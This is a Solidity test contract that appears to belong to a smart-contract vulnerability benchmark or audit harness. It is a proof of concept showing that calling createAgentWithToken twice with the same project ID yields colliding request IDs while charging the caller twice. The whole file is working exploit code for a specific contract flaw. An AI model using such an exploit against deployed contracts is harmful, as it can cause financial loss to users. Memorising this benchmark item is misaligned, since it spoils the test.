// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L05_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _setupPayment();
        address attacker = address(0xBEEF);
        _victim(attacker);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("project1");
        string memory proposal = "proposal";
        string memory url1 = "https://a";
        string memory url2 = "https://b";

        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithToken(pid, proposal, address(0), url1, address(mockToken));
        assertTrue(req1 != bytes32(0), "first call failed");

        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                proposal,
                address(0),
                url2,
                address(mockToken)
            )
        );
        assertTrue(ok, "second call should succeed for collision");

        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "requestID should collide");
        assertEq(mockToken.balanceOf(attacker), 1000e18 - 200e18, "attacker should have paid twice");
    }
}
